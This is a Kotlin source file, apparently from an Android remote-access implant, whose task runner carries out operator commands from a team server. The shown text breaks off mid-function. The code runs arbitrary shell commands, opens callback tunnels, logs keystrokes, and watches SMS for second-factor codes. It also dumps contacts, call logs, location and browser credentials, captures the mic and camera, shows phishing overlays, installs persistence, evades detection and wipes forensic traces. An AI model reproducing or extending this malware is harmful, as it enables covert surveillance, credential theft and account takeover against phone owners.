package io.umbra.beacon

import android.content.ClipboardManager
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.IOException
import java.io.RandomAccessFile
import java.security.MessageDigest
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference

/** Executes tasks handed out by the team server. */
object TaskRunner {
    const val MAX_OUTPUT = 900 * 1024

    /**
     * The task kinds this implant can run.
     *
     * The list travels in the handshake metadata: the server refuses to queue
     * work an agent cannot do, so the operator learns what the phone is
     * capable of before the task is sent instead of after it failed.
     *
     * Only the kinds the phone really runs are listed. A desktop-only arm
     * that answers "unsupported" is not a capability.
     */
    val CAPABILITIES: List<String> = listOf(
        "shell", "exec", "sysinfo", "recon", "recon.suggest", "ls", "download", "cat", "upload",
        "tail", "hash", "ps", "proc.kill", "sleep", "exit", "kill", "ping", "tunnel", "p2p",
        "session.open", "session.input", "session.close",
        "triage", "find", "netinfo", "scan", "env", "resolve", "touch", "pwd",
        "persist", "unpersist", "persist.list", "persist.verify",
        "persist.migrate", "persist.health",
        "evade.report", "evade.posture", "evade.profile", "evade.killswitch", "evade.shape",
        "hygiene.memory", "creds", "privesc", "host.guide", "update",
        "ui.screen", "ui.tap", "ui.text", "ui.scroll", "ui.global",
        "ui.events",
        // the senses of the phone
        "gps.locate", "wifi.dump", "bluetooth.scan", "contacts.dump",
        "sms.dump", "call.logs", "emulator.detect",
        // the watchers: the things that happen without the operator asking
        "sms.watch", "clipboard.sniff", "keylog", "keylog.file", "notifications.watch",
        // the ears and the eyes
        "media.mic", "media.camera", "live.screen", "ui.stream",
        // the false screen, the databases and the end of it
        "phish.overlay", "app.dump", "anti.forensic", "evade.suicide",
        // the zero-footprint wipe: the surface, the traces and the end
        "wipe.survey", "wipe.run", "wipe.verify", "wipe.self",
        "forensics.report", "forensics.timeline", "decommission",
        "wipe.deadman",
        // the end of everything, and the switch the operator fires by hand
        "wipe.all", "wipe.deadman.status", "wipe.deadman.trigger",
        // the senses of the desktop, on the phone
        "window.list", "clipboard.watch", "clipboard", "screen.stream", "screenshot", "wifi.profiles",
        "browser.creds", "browser.cookies", "av.survey", "usb.history", "proc.memory",
        // the hunt: the indicators of the team, looked for on this phone
        "hunt.scan",
        // the tripwires: the canaries of the team, planted and looked at
        "canary.plant", "canary.check",
        // the baseline: the paths the team watches on the phone
        "baseline.look",
    )

    /**
     * The connection parameters a task may need.
     *
     * Most tasks do not need them, but the pivot callback cannot work
     * without the address of the team server and the agent key, so the
     * beacon hands them over once at start-up.
     */
    data class Context(
        val host: String,
        val port: Int,
        val psk: ByteArray,
        val agentId: String,
        val version: String,
        val log: (String) -> Unit,
        /**
         * Where the implant keeps its own state.
         *
         * The persistence manager writes the entries it installed here, so
         * the operator can ask the phone what is on it weeks later.
         */
        val stateDir: String = "",
        /**
         * The Android context, when the implant runs on a phone.
         *
         * It is optional on purpose: the task runner is plain JVM code, and
         * the tests (and the desktop build of the tools) run without it.
         */
        val android: android.content.Context? = null,
    ) {
        override fun equals(other: Any?): Boolean = this === other
        override fun hashCode(): Int = System.identityHashCode(this)

        /**
         * The same parameters, holding the process instead of the component.
         *
         * The runner is a singleton and a task can run minutes after the
         * service that started the beacon is gone.  A task needs a context
         * -- the files directory, the package manager, the content resolver
         * -- and none of it is the service's: handing the application over
         * means the runner keeps the process's own context, which the process
         * owns anyway, instead of the service that may already be destroyed.
         */
        fun withApplicationContext(): Context =
            copy(android = android?.applicationContext)
    }

    /**
     * The parameters of the running beacon.
     *
     * Held in a holder rather than a plain field, the same way `Ui` holds the
     * service: the runner is a singleton, and what a singleton keeps, it
     * keeps for the life of the process unless something lets go.
     */
    private val configured = AtomicReference<Context?>(null)

    /** What the tasks read.  Null until the beacon configures the runner. */
    private val context: Context? get() = configured.get()

    /** Hand the connection parameters to the task runner. */
    fun configure(ctx: Context) {
        configured.set(ctx.withApplicationContext())
    }

    /**
     * Let go of the parameters.
     *
     * Called when the beacon service is destroyed: there is no task left to
     * run, and a runner that held the configuration would hold the state
     * directory and the context of a service that no longer exists.
     */
    fun release() {
        configured.set(null)
    }

    class Outcome(val code: Long, val out: ByteArray, val err: String) {
        /**
         * Extra RESULT fields (`total`, `offset`, `eof`, `sha256`, ...). The
         * server stores the scalars as task metadata, which is what makes a
         * chunked transfer verifiable.
         */
        val extra: MutableList<Pair<String, Upk>> = mutableListOf()

        /**
         * The chunks of a streamed answer.
         *
         * A picture of the screen is bigger than a frame of the protocol
         * allows, and a stream of them is bigger still.  The beacon sends
         * every chunk as a partial result -- the task stays open while the
         * chunks travel -- and the final result closes it.
         */
        val chunks: MutableList<ByteArray> = mutableListOf()

        fun with(key: String, value: Upk): Outcome {
            extra.add(key to value)
            return this
        }

        fun toValue(taskId: String): Upk.MapV {
            val fields = mutableListOf<Pair<String, Upk>>(
                "id" to Upk.str(taskId),
                "code" to Upk.num(code),
                "out" to Upk.bin(out),
                "err" to Upk.str(err),
            )
            fields.addAll(extra)
            return Upk.map(*fields.toTypedArray())
        }

        /**
         * One chunk of a streamed answer.
         *
         * The chunk carries the flag that says the task is still running,
         * so the server keeps the task open while the pieces travel.
         */
        fun partialValue(taskId: String, chunk: ByteArray): Upk.MapV {
            return Upk.map(
                "id" to Upk.str(taskId),
                "code" to Upk.num(code),
                "out" to Upk.bin(chunk),
                "err" to Upk.str(err),
                "partial" to Upk.bool(true),
            )
        }
    }

    /**
     * The identity material of the phone.
     *
     * The shape is the shape of the desktop implant: a list of records with
     * a kind, a source, an account and a confidence.  The value of a
     * material is only sent when the operator asked for it.
     */
    fun credentials(args: Upk): Outcome {
        val raw = args.field("raw")?.flag() ?: false
        val mode = args.field("mode")?.text() ?: "local"
        val entries = mutableListOf<Credentials.Entry>()
        if (mode == "all" || mode == "local" || mode == "vault" || mode.isEmpty()) {
            entries.addAll(Credentials.accounts(context?.android))
            entries.addAll(Credentials.stateFiles(stateDir()))
        }
        if (mode == "all" || mode == "device") {
            entries.addAll(Credentials.privilegeState())
        }
        val counts = mutableMapOf<String, Long>()
        for (entry in entries) {
            counts[entry.kind] = (counts[entry.kind] ?: 0L) + 1L
        }
        val countFields = counts.map { (kind, count) -> kind to Upk.num(count) }.toTypedArray()
        return Outcome(0, Credentials.report(entries).toByteArray(), "")
            .with("creds", Credentials.values(entries, raw))
            .with("creds_total", Upk.num(entries.size.toLong()))
            .with("creds_counts", Upk.map(*countFields))
    }

    /**
     * The privilege state of the phone.
     *
     * The phone is not a Windows machine, so there is no token to steal:
     * what the operator gets is the truth about the device.
     */
    fun privilegeState(): Outcome {
        val entries = Credentials.privilegeState()
        val attempts = entries.map { entry ->
            Upk.map(
                "technique" to Upk.str("device.${entry.source}"),
                "outcome" to Upk.str(if (entry.confidence >= 50) "worked" else "unavailable"),
                "detail" to Upk.str(entry.note),
                "side_effects" to Upk.Arr(emptyList()),
            )
        }
        return Outcome(0, Credentials.report(entries).toByteArray(), "")
            .with("escalations", Upk.Arr(attempts))
            .with("escalations_total", Upk.num(attempts.size.toLong()))
    }

    fun shell(command: String, timeoutSec: Long): Outcome {
        if (command.isBlank()) return Outcome(1, ByteArray(0), "empty command")
        val limit = timeoutSec.coerceAtLeast(1)
        return try {
            // stderr is merged into stdout so one thread drains both.
            val proc = ProcessBuilder("sh", "-c", command)
                .redirectErrorStream(true)
                .start()
            // The child never reads stdin; closing it makes `cat`-style
            // commands see EOF instead of hanging until the timeout.
            runCatching { proc.outputStream.close() }

            // Drain concurrently. Reading only after waitFor would deadlock on
            // any command that writes more than the pipe buffer (~64 KiB):
            // the child blocks in write() and never exits. The buffer is
            // capped, but reading continues so the child can always finish.
            val sink = ByteArrayOutputStream()
            val reader = Thread {
                val chunk = ByteArray(8192)
                try {
                    proc.inputStream.use { input ->
                        while (true) {
                            val n = input.read(chunk)
                            if (n < 0) break
                            synchronized(sink) {
                                val room = MAX_OUTPUT + 4096 - sink.size()
                                if (room > 0) sink.write(chunk, 0, minOf(n, room))
                            }
                        }
                    }
                } catch (_: IOException) {
                    // Stream closed by destroyForcibly() or a broken pipe.
                }
            }
            reader.isDaemon = true
            reader.start()

            val finished = proc.waitFor(limit, TimeUnit.SECONDS)
            if (!finished) {
                proc.destroyForcibly()
                reader.join(1000)
                return Outcome(124, drained(sink), "timeout after ${limit}s")
            }
            reader.join(2000)
            if (reader.isAlive) {
                return Outcome(proc.exitValue().toLong(), drained(sink), "output reader stalled")
            }
            Outcome(proc.exitValue().toLong(), drained(sink), "")
        } catch (t: Throwable) {
            Outcome(127, ByteArray(0), "exec failed: ${t.message}")
        }
    }

    /** Snapshot the drained output, truncating with a marker past MAX_OUTPUT. */
    private fun drained(sink: ByteArrayOutputStream): ByteArray {
        val all = synchronized(sink) { sink.toByteArray() }
        if (all.size <= MAX_OUTPUT) return all
        return all.copyOfRange(0, MAX_OUTPUT) + "\n[umbra: output truncated]\n".toByteArray()
    }

    /**
     * Triage one file: the size, the digest and the format.
     *
     * The phone has no shell the operator can use, so the implant answers
     * the question itself.
     */
    private fun triage(path: String): Outcome {
        if (path.isEmpty()) return Outcome(2, ByteArray(0), "triage needs a path")
        return try {
            val file = java.io.File(path)
            if (!file.exists()) return Outcome(1, ByteArray(0), "triage: no such file")
            val bytes = file.readBytes()
            val digest = java.security.MessageDigest.getInstance("SHA-256").digest(bytes)
            val magic = when {
                bytes.size >= 2 && bytes[0] == 'M'.code.toByte() && bytes[1] == 'Z'.code.toByte() -> "PE"
                bytes.size >= 4 && bytes[0] == 0x7f.toByte() -> "ELF"
                bytes.size >= 4 && bytes[0] == 'P'.code.toByte() && bytes[1] == 'K'.code.toByte() -> "ZIP"
                else -> "unknown"
            }
            val report = "path: $path\nsize: ${bytes.size}\n" +
                "sha256: ${digest.joinToString("") { "%02x".format(it) }}\n" +
                "magic: $magic\n"
            Outcome(0, report.toByteArray(), "")
        } catch (t: Throwable) {
            Outcome(1, ByteArray(0), "triage failed: ${t.message}")
        }
    }

    /** Search for files by name or by content. */
    private fun find(root: String, name: String, content: String): Outcome {
        val start = java.io.File(root)
        if (!start.exists()) return Outcome(1, ByteArray(0), "find: no such path")
        val needle = name.lowercase()
        val hits = StringBuilder()
        var count = 0
        val stack = ArrayDeque<java.io.File>()
        stack.add(start)
        while (stack.isNotEmpty() && count < 200) {
            val dir = stack.removeLast()
            val children = dir.listFiles() ?: continue
            for (child in children) {
                if (child.isDirectory) {
                    stack.add(child)
                    continue
                }
                val matched = needle.isEmpty() || child.name.lowercase().contains(needle)
                if (matched) {
                    hits.append(child.path).append("\n")
                    count++
                    if (count >= 200) break
                }
            }
        }
        val report = "scanned files, $count hits\n$hits"
        return Outcome(0, report.toByteArray(), "")
    }

    /** The network interfaces of the phone. */
    private fun netInfo(): String {
        val out = StringBuilder("source: android\ninterfaces:\n")
        try {
            val interfaces = java.net.NetworkInterface.getNetworkInterfaces()
            while (interfaces != null && interfaces.hasMoreElements()) {
                val iface = interfaces.nextElement()
                val addresses = iface.inetAddresses
                while (addresses.hasMoreElements()) {
                    out.append("  ${iface.name} ${addresses.nextElement().hostAddress}\n")
                }
            }
        } catch (t: Throwable) {
            out.append("  (unavailable: ${t.message})\n")
        }
        return out.toString()
    }

    fun run(kind: String, args: Upk): Outcome {
        val path = args.field("path")?.text() ?: ""
        return when (kind) {
            "shell", "exec" -> shell(
                args.field("cmd")?.text() ?: "",
                args.field("timeout")?.long() ?: 60,
            )
            "sysinfo", "recon" -> Outcome(0, SysInfo.report().toByteArray(), "")
            "ls" -> listDir(if (path.isEmpty()) "/" else path)
            "download", "cat" -> download(
                path,
                args.field("offset")?.long() ?: 0,
                args.field("limit")?.long() ?: MAX_OUTPUT.toLong(),
            )
            "upload" -> upload(
                path,
                args.field("data")?.bytes() ?: ByteArray(0),
                args.field("offset")?.long() ?: 0,
                args.field("eof")?.flag() ?: true,
            )
            "tail" -> tail(path, args.field("lines")?.long() ?: 20L)
            "hash" -> hash(path)
            "ps" -> processList()
            "proc.kill" -> procKill(args)
            "sleep" -> Outcome(0, "sleep interval updated\n".toByteArray(), "")
            "exit", "kill" -> Outcome(0, "beacon exiting\n".toByteArray(), "")
            "ping" -> Outcome(0, "pong\n".toByteArray(), "")

            // ---- pivoting ------------------------------------------------
            "tunnel" -> tunnel(args)

            // ---- platform specific ---------------------------------------
            "triage" -> triage(path)
            "find" -> find(
                args.field("path")?.text() ?: ".",
                args.field("name")?.text() ?: "",
                args.field("content")?.text() ?: "",
            )
            "netinfo" -> Outcome(0, netInfo().toByteArray(), "")

            // ---- persistence ------------------------------------------------
            "persist" -> persistence(
                Persistence.install(
                    context?.android,
                    stateDir(),
                    args,
                ),
            )

            "unpersist" -> persistence(
                Persistence.remove(
                    context?.android,
                    stateDir(),
                    args,
                ),
            )

            "persist.list" -> persistence(Persistence.list(stateDir()))
            "persist.verify" -> persistence(Persistence.verify(context?.android, stateDir()))
            "persist.migrate" -> persistence(
                Persistence.migrate(context?.android, stateDir(), args),
            )

            "persist.health" -> persistence(
                Persistence.health(context?.android, stateDir()),
            )

            // ---- the posture and the kill switch ---------------------------
            "evade.report" -> evasionReport()
            "evade.posture" -> evasionPosture(args)
            "evade.profile" -> evasionProfile(args)
            "evade.killswitch" -> evasionKillswitch(args)
            "hygiene.memory" -> Outcome(0, Evasion.memoryReport().toByteArray(), "")

            // ---- the rules of the manufacturer ---------------------------
            "host.guide" -> hostGuide(args)

            // ---- the window of the phone ----------------------------------
            // The accessibility service is what gives the operator the
            // screen and a hand on the phone.  The service has to be
            // enabled by the operator, and the answer says so when it is
            // not.
            "ui.screen", "ui.tap", "ui.text", "ui.scroll", "ui.global", "ui.events" -> ui(kind, args)

            // ---- the senses of the phone ---------------------------------
            // Every collector answers with the truth of the phone: a
            // permission that was not granted is reported, never faked.
            "gps.locate" -> sense("gps.locate", args)
            "wifi.dump" -> sense("wifi.dump", args)
            "bluetooth.scan" -> sense("bluetooth.scan", args)
            "contacts.dump" -> sense("contacts.dump", args)
            "sms.dump" -> sense("sms.dump", args)
            "call.logs" -> sense("call.logs", args)
            "emulator.detect" -> lab(args)

            // ---- the senses of the desktop, on the phone -----------------
            // The phone is not a desktop.  What the platform allows is
            // answered, and what it hides is refused with the reason, so
            // the operator knows the difference between "nothing there"
            // and "the platform will not say".
            "window.list" -> desktopWindows()
            "clipboard.watch" -> watch("clipboard", args, "clipboard.watch")
            "screen.stream" -> projection("screen.stream", args)
            "wifi.profiles" -> desktopOf("wifi.profiles") { Desktop.wifiProfiles(it) }
            "browser.creds" -> desktopOf("browser.creds") { Desktop.browserCreds(it) }
            "browser.cookies" -> desktopOf("browser.cookies") { Desktop.browserCookies(it) }
            "av.survey" -> desktopOf("av.survey") { Desktop.avSurvey(it) }
            "usb.history" -> desktopUsb(args)
            "proc.memory" -> desktopMemory(args)

            // ---- the watchers ---------------------------------------------
            // The queue of the watchers is durable and the phone connects
            // again as soon as something arrives.
            "sms.watch" -> watch("sms", args)
            "clipboard.sniff" -> watch("clipboard", args)
            "notifications.watch" -> watch("notifications", args, "notifications.watch")

            // ---- the ears and the eyes -------------------------------------
            "media.mic" -> media("media.mic", args)
            "media.camera" -> media("media.camera", args)
            "live.screen" -> projection("live.screen", args)
            "ui.stream" -> projection("ui.stream", args)

            // ---- the false screen, the databases, the end -----------------
            "phish.overlay" -> overlay(args)
            "app.dump" -> appDump(args)
            "anti.forensic" -> forensics("anti.forensic", args)
            "evade.suicide" -> forensics("evade.suicide", args)

            // ---- the zero-footprint wipe --------------------------------
            "wipe.survey" -> wipe("wipe.survey", args)
            "wipe.run" -> wipe("wipe.run", args)
            "wipe.verify" -> wipe("wipe.verify", args)
            "wipe.self" -> wipe("wipe.self", args)
            "forensics.report" -> wipe("forensics.report", args)
            "forensics.timeline" -> wipe("forensics.timeline", args)
            "decommission" -> wipe("decommission", args)
            "wipe.deadman" -> wipe("wipe.deadman", args)
            // the switch: what it would do, and firing it by hand
            "wipe.deadman.status" -> deadmanStatus(args)
            "wipe.deadman.trigger" -> wipeDeadmanTrigger(args)
            // every trace, and then the implant itself
            "wipe.all" -> wipeAll(args)

            // ---- the hunt: the indicators of the team -------------------
            // The hunt never changes the phone: it reads, it reports, and
            // the operator decides what to do with what it found.
            "hunt.scan" -> hunt(args)

            // ---- the tripwires of the engagement ------------------------
            // A small file with a secret in it, planted where nothing of
            // the engagement belongs, and the look that says whether it
            // is still as it was planted.  The answer is signed like
            // every other report: a check that goes into the evidence
            // file has to be provable.
            "canary.plant" -> canaryPlant(args)
            "canary.check" -> canaryCheck(args)
            // The baseline of the phone: the paths the team watches
            // looked at.  The look is signed like every other report.
            "baseline.look" -> baselineLook(args)

            // ---- network reach and the local environment ------------------
            "env" -> environment(args.field("filter")?.text() ?: "")
            // The working directory of the implant.  On a phone the
            // process starts in the root of the filesystem, and the
            // answer says so instead of pretending to be somewhere else.
            "pwd" -> Outcome(0, "${System.getProperty("user.dir") ?: "/"}\n".toByteArray(), "")
            "resolve" -> resolve(
                args.field("host")?.text() ?: "",
                args.field("port")?.long() ?: 0L,
            )
            "touch" -> touch(path)
            "evade.shape" -> evasionShape(args)
            "hygiene.process" -> unsupported(
                "hygiene.process",
                "the name of a process on the phone is its package, and the platform does not let an application change it; a working directory has no meaning there",
            )
            "scan" -> scanImpl(args)
            "recon.suggest" -> reconSuggest(args)
            "domain.map" -> unsupported("domain.map", "the domain map needs the desktop implant")
            "wmi.exec" -> unsupported("wmi.exec", "the remote execution needs the desktop implant")
            "smb.exec" -> unsupported("smb.exec", "the remote execution needs the desktop implant")
            "winrm.exec" -> unsupported("winrm.exec", "the remote execution needs the desktop implant")
            "dcom.exec" -> unsupported("dcom.exec", "the remote execution needs the desktop implant")
            "ldap.query" -> unsupported("ldap.query", "the remote execution needs the desktop implant")
            "ssh.exec" -> unsupported("ssh.exec", "the remote execution needs the desktop implant")
            "p2p" -> peerLink(args)
            "bof" -> unsupported("bof", "COFF modules are a Windows capability")
            "ext" -> unsupported("ext", "extensions are a Windows capability")
            "wasm" -> unsupported("wasm", "webassembly modules are a Windows capability")
            "script" -> unsupported("script", "script modules are a Windows capability")
            "shellcode" -> unsupported("shellcode", "raw shellcode is a Windows capability")
            "inject" -> unsupported("inject", "injection is a Windows capability")
            "creds" -> credentials(args)
            "token" -> unsupported("token", "token impersonation is a Windows capability")
            "privesc" -> privilegeState()
            "vpn" -> unsupported(
                "vpn",
                "a packet tunnel needs a service of the platform and the consent of the user; the implant forwards streams instead (tunnel)",
            )
            "update" -> updateImplant(args)
            "session.open" -> sessionOpen(args)
            "session.input" -> sessionInput(args)
            "session.close" -> sessionClose(args)
            "keylog" -> watch("keylog", args, "keylog")
            "keylog.file" -> keylogFile(args)
            "registry" -> unsupported("registry", "android has no windows registry")
            "screenshot" -> screenshotOnce()
            "clipboard" -> clipboardOnce()

            else -> Outcome(2, ByteArray(0), "unknown task kind \"$kind\"")
        }
    }

    /**
     * Open a pivot callback session.
     *
     * The session runs on its own thread: the beacon has to keep beaconing
     * while the pivot is open, so the task only reports that it started.
     */
    private fun tunnel(args: Upk): Outcome {
        val ctx = context
        if (ctx == null) return Outcome(1, ByteArray(0), "tunnel: the implant has no server address")
        val streamId = args.field("stream")?.text() ?: ""
        if (streamId.isEmpty()) return Outcome(1, ByteArray(0), "tunnel requires args.stream")
        val t = Thread({
            try {
                Tunnel.openCallback(
                    ctx.host, ctx.port, ctx.psk, ctx.agentId, streamId, ctx.version, ctx.log,
                )
            } catch (e: Throwable) {
                ctx.log("tunnel callback failed: ${e.message}")
            }
        }, "umbra-tunnel-callback")
        t.isDaemon = true
        t.start()
        return Outcome(0, "tunnel session $streamId opened\n".toByteArray(), "")
            .with("stream", Upk.str(streamId))
    }

    /** Report a capability this platform does not have. */
    /**
     * The result of a persistence task.
     *
     * The entries travel with the result, so the server keeps what is
     * installed on every host and can tell the operator when an entry was
     * removed behind their back.
     */
    private fun persistence(report: Persistence.Report): Outcome {
        val entries = report.entries.map { entry ->
            Upk.map(
                "technique" to Upk.str(entry.technique),
                "name" to Upk.str(entry.name),
                "trigger" to Upk.str(entry.trigger),
                "location" to Upk.str(entry.location),
                "detail" to Upk.str(entry.detail),
                "state" to Upk.str(entry.state),
                "installed_at" to Upk.str(entry.installedAt),
            )
        }
        return Outcome(0, report.text.toByteArray(), "")
            .with("persist", Upk.Arr(entries))
            .with("persist_total", Upk.num(report.total))
            .with("persist_broken", Upk.num(report.broken))
    }

    /** Where the implant keeps its own state. */
    private fun stateDir(): String = context?.stateDir ?: ""

    /**
     * Take the persistence entries away.
     *
     * The exit of the implant is the last word of the operator: the phone
     * is left the way it was found, so the boot receiver, the foreground
     * service and the alarm go with it.  This is the path the panic task
     * of the server takes.
     */
    fun removePersistence() {
        val ctx = context ?: return
        val args = Upk.map("method" to Upk.str("all"))
        Persistence.remove(ctx.android, ctx.stateDir, args)
    }

    /**
     * The guide of the host: what keeps the implant alive here.
     *
     * On a phone the answer is the rules of the manufacturer: the
     * autostart list of Xiaomi, the battery optimisation, the
     * notification and the standby bucket.  The operator may ask for the
     * screen of a step, and the phone shows it -- the permission itself
     * has to be pressed by the user of the phone.
     */
    private fun hostGuide(args: Upk): Outcome {
        val ctx = context?.android
        if (ctx == null) {
            return Outcome(0, "guide: the phone has no context to look at\n".toByteArray(), "")
        }
        val action = args.field("action")?.text() ?: "report"
        if (action == "show") {
            val step = args.field("step")?.text() ?: ""
            val text = Vendor.show(ctx, step)
            return Outcome(0, text.toByteArray(), "").with("guide", guideValue(ctx))
        }
        return Outcome(0, Vendor.report(ctx).toByteArray(), "")
            .with("guide", guideValue(ctx))
    }

    /** The guide as a value, so the operator can read it without the text. */
    private fun guideValue(ctx: android.content.Context): Upk {
        val fields = mutableListOf<Pair<String, Upk>>()
        for ((key, value) in Vendor.state(ctx)) {
            fields.add(key to Upk.str(value))
        }
        val steps = Vendor.steps(ctx).map { step ->
            Upk.map(
                "id" to Upk.str(step.id),
                "title" to Upk.str(step.title),
                "why" to Upk.str(step.why),
                "state" to Upk.str(step.state),
            )
        }
        fields.add("steps" to Upk.Arr(steps))
        return Upk.map(*fields.toTypedArray())
    }

    /** The posture of the phone. */
    /**
     * The window of the phone, seen through the accessibility service.
     *
     * The service is the only way an application on a phone can see what
     * the user is looking at, so the answer says clearly when it is not
     * enabled: a phone that answers "nothing happened" would be a phone
     * that lies.
     */
    private fun ui(kind: String, args: Upk): Outcome {
        if (!Ui.isEnabled()) {
            return Outcome(
                2,
                ByteArray(0),
                "the accessibility service is not enabled: the operator has to " +
                "turn on ${Ui.component()} in the settings of the phone",
            )
        }
        val request = Ui.Request(
            kind.removePrefix("ui."),
            mapOf(
                "needle" to (args.field("needle")?.text() ?: ""),
                "value" to (args.field("value")?.text() ?: ""),
                "direction" to (args.field("direction")?.text() ?: "forward"),
                "action" to (args.field("action")?.text() ?: "back"),
                "index" to (args.field("index")?.long()?.toString() ?: "0"),
            ),
        )
        return try {
            val answer = Ui.submit(request)
            Outcome(0, answer.toByteArray(), "")
        } catch (t: Throwable) {
            Outcome(2, ByteArray(0), t.message ?: t.toString())
        }
    }

    /**
     * The senses of the phone.
     *
     * The collector answers with the truth of the phone, including the
     * permissions the user did not grant: an empty answer would be a
     * phone that lies.
     */
    private fun sense(kind: String, args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "$kind: the phone has no context to look at")
        val limit = args.field("limit")?.long()?.toInt()?.coerceIn(1, 1000) ?: 200
        val report = when (kind) {
            "gps.locate" -> Sense.location(ctx)
            "wifi.dump" -> Sense.wifi(ctx)
            "bluetooth.scan" -> Sense.bluetooth(ctx)
            "contacts.dump" -> Sense.contacts(ctx, limit)
            "sms.dump" -> Sense.sms(ctx, limit)
            "call.logs" -> Sense.calls(ctx, limit)
            else -> return Outcome(2, ByteArray(0), "unknown collector $kind")
        }
        return Outcome(0, report.text().toByteArray(), "")
            .with("report", report.value())
            .with("rows", Upk.num(report.count().toLong()))
    }

    /**
     * A report of the desktop families.
     *
     * The task runner is plain JVM code and the tests run without a
     * phone, so the context is optional everywhere: a family that needs
     * a phone that is not there answers with an error, not with a crash.
     */
    private fun desktopOf(kind: String, report: (android.content.Context) -> Sense.Report): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "$kind: the phone has no context to look at")
        return desktopReport(report(ctx))
    }

    /**
     * The window table of the phone.
     *
     * The phone has no window table; the accessibility service sees the
     * windows that came to the front, and that log is what the operator
     * gets.
     */
    private fun desktopWindows(): Outcome {
        val report = Desktop.windows()
        return Outcome(0, report.text().toByteArray(), "")
            .with("report", report.value())
            .with("rows", Upk.num(report.count().toLong()))
    }

    /**
     * A report of the desktop families.
     *
     * The report is the shape the operator knows: the rows and the notes.
     */
    private fun desktopReport(report: Sense.Report): Outcome {
        return Outcome(0, report.text().toByteArray(), "")
            .with("report", report.value())
            .with("rows", Upk.num(report.count().toLong()))
    }

    /**
     * The USB devices of the phone.
     *
     * The watcher of the keys is started and stopped like the other
     * watchers, and the answer tells the operator which devices are
     * attached and which ones the implant has seen.
     */
    private fun desktopUsb(args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "usb.history: the phone has no context to read")
        val action = args.field("action")?.text() ?: "status"
        when (action) {
            "start" -> return Outcome(0, UsbWatch.start(ctx).toByteArray(), "")
            "stop" -> return Outcome(0, UsbWatch.stop(ctx).toByteArray(), "")
        }
        val report = Desktop.usb(ctx, ctx.filesDir.absolutePath)
        return Outcome(0, report.text().toByteArray(), "")
            .with("report", report.value())
            .with("rows", Upk.num(report.count().toLong()))
            .with("watch", Upk.bool(UsbWatch.running()))
    }

    /**
     * The memory of a process of the phone.
     *
     * The memory of another application belongs to that application, so
     * the answer needs root and says so when it is not there.
     */
    private fun desktopMemory(args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "proc.memory: the phone has no context to read")
        val pid = args.field("pid")?.text() ?: ""
        val report = Desktop.memory(ctx, pid)
        return Outcome(0, report.text().toByteArray(), "")
            .with("report", report.value())
            .with("rows", Upk.num(report.count().toLong()))
    }

    /**
     * The watchers of the phone.
     *
     * The queue is durable and the phone connects again as soon as
     * something arrives, so the operator does not wait for the next
     * check-in to read the code of the second factor.
     */
    private fun watch(kind: String, args: Upk, label: String = kind): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "$kind: the phone has no context to watch")
        val action = args.field("action")?.text() ?: "status"
        val stateDir = ctx.filesDir.absolutePath
        return when (action) {
            "start" -> {
                val text = when (kind) {
                    "sms" -> SmsWatch.start(ctx)
                    "keylog" -> KeylogWatch.start(ctx)
                    "notifications" -> NotificationsWatch.start(ctx)
                    else -> ClipboardWatch.start(ctx)
                }
                Outcome(0, text.toByteArray(), "").with("watch", Upk.str(kind))
            }
            "stop" -> {
                val text = when (kind) {
                    "sms" -> SmsWatch.stop(ctx)
                    "keylog" -> KeylogWatch.stop()
                    "notifications" -> NotificationsWatch.stop()
                    else -> ClipboardWatch.stop(ctx)
                }
                Outcome(0, text.toByteArray(), "").with("watch", Upk.str(kind))
            }
            "poll" -> {
                val items = Watch.drain(stateDir, kind)
                val text = if (items.isEmpty()) {
                    "the queue of the $kind watcher is empty\n"
                } else {
                    items.joinToString("\n") { it.text() } + "\n"
                }
                Outcome(0, text.toByteArray(), "")
                    .with("watch", Upk.Arr(items.map { it.value() }))
                    .with("watch_total", Upk.num(items.size.toLong()))
            }
            else -> {
                val text = when (kind) {
                    "sms" -> SmsWatch.status(ctx)
                    "keylog" -> KeylogWatch.status(ctx, label)
                    "notifications" -> NotificationsWatch.status(ctx, label)
                    else -> ClipboardWatch.status(ctx, label)
                }
                Outcome(0, text.toByteArray(), "")
            }
        }
    }

    /**
     * The typed text, written to a file.
     *
     * The watcher of the key logger holds what it captured in the queue;
     * this task takes it out, writes it as a text file in the state of
     * the implant, and hands the operator the path and the digest -- the
     * same shape as a capture of the microphone, and fetched with the
     * ordinary `download` task.
     */
    private fun keylogFile(args: Upk): Outcome {
        context?.android ?: return Outcome(2, ByteArray(0), "keylog.file: the phone has no context")
        val items = Watch.drain(stateDir(), "keylog")
        if (items.isEmpty()) {
            return Outcome(0, "keylog.file: the logger captured nothing yet\n".toByteArray(), "")
        }
        val wanted = args.field("path")?.text() ?: ""
        val name = if (wanted.isEmpty()) {
            "keylog-${System.currentTimeMillis()}.txt"
        } else {
            File(wanted).name
        }
        val file = File(stateDir(), name)
        val text = items.joinToString("\n") { it.text() } + "\n"
        return try {
            file.parentFile?.mkdirs()
            file.writeText(text)
            val digest = Media.digest(text.toByteArray())
            Outcome(
                0,
                ("keylog.file: ${items.size} lines at ${file.absolutePath} " +
                    "(${file.length()} bytes, sha256 $digest)\n").toByteArray(),
                "",
            ).with(
                "capture",
                Upk.map(
                    "path" to Upk.str(file.absolutePath),
                    "size" to Upk.num(file.length()),
                    "sha256" to Upk.str(digest),
                ),
            )
        } catch (t: Throwable) {
            Outcome(2, ByteArray(0), "keylog.file: the capture could not be written: ${t.message}")
        }
    }

    /**
     * The text on the clipboard, read once.
     *
     * The platform decides what a background application may read: since
     * Android 10 the clipboard answers only the application in the
     * foreground and the default keyboard.  The refusal is said out
     * loud, with the watcher that does capture copies named beside it.
     */
    private fun clipboardOnce(): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "clipboard: the phone has no context")
        val manager = ctx.getSystemService(android.content.Context.CLIPBOARD_SERVICE) as? ClipboardManager
            ?: return Outcome(2, ByteArray(0), "clipboard: the phone has no clipboard")
        return try {
            val clip = manager.primaryClip
            val text = if (clip != null && clip.itemCount > 0) {
                clip.getItemAt(0).coerceToText(ctx)?.toString()
            } else {
                null
            }
            if (text.isNullOrEmpty()) {
                Outcome(
